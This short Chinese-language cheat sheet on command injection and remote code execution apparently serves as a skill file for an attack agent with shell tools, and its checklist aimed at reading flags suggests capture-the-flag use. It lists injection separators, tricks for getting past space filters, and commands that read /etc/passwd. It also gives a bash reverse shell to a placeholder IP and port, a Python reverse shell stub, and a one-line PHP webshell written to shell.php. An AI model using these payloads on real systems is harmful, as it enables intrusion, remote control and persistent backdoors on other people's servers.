---
tags: web,rce,command injection,shell
tools: exploit_templates, execute_shell_command
---

# 命令注入与 RCE

命令注入分隔符: ; (Linux/Windows), | (管道), || (或), & (后台), && (与), `cmd` (反引号, Linux), $(cmd) (命令替换, Linux). 空格绕过: ${IFS}, {cat,/etc/passwd}, %09(tab). 常见命令: id, whoami, uname -a, cat /etc/passwd, ls -la, which python/python3/nc/bash. 反弹 shell: bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1', python3 -c 'import socket...'. 文件写入: echo '<?php system($_GET[1]);?>' > shell.php.

## Checklist

1. 测试分隔符; 2. 确认命令执行; 3. 读 flag; 4. 考虑反弹 shell; 5. 尝试 webshell 写入